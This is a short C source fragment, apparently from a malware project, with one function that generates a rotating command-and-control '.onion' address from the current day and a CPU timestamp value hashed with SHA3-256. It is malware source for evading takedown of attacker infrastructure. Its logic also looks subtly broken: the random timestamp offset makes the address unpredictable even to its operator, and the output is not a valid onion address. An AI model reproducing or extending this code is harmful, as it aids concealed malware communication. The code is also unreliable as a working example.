#include "../../include/leviathan.h"
void dod_mutate_c2_address(char*out){time_t n=time(0);u32 day=(u32)(n/86400);u32 offset=(u32)(__rdtsc()&0xFFF);u8 seed[32];*(u32*)seed=day+offset;sha3_256(seed,4,(u8*)seed);snprintf(out,64,"%02x%02x%02x%02x%02x%02x.c2.onion",seed[0],seed[1],seed[2],seed[3],seed[4],seed[5]);}
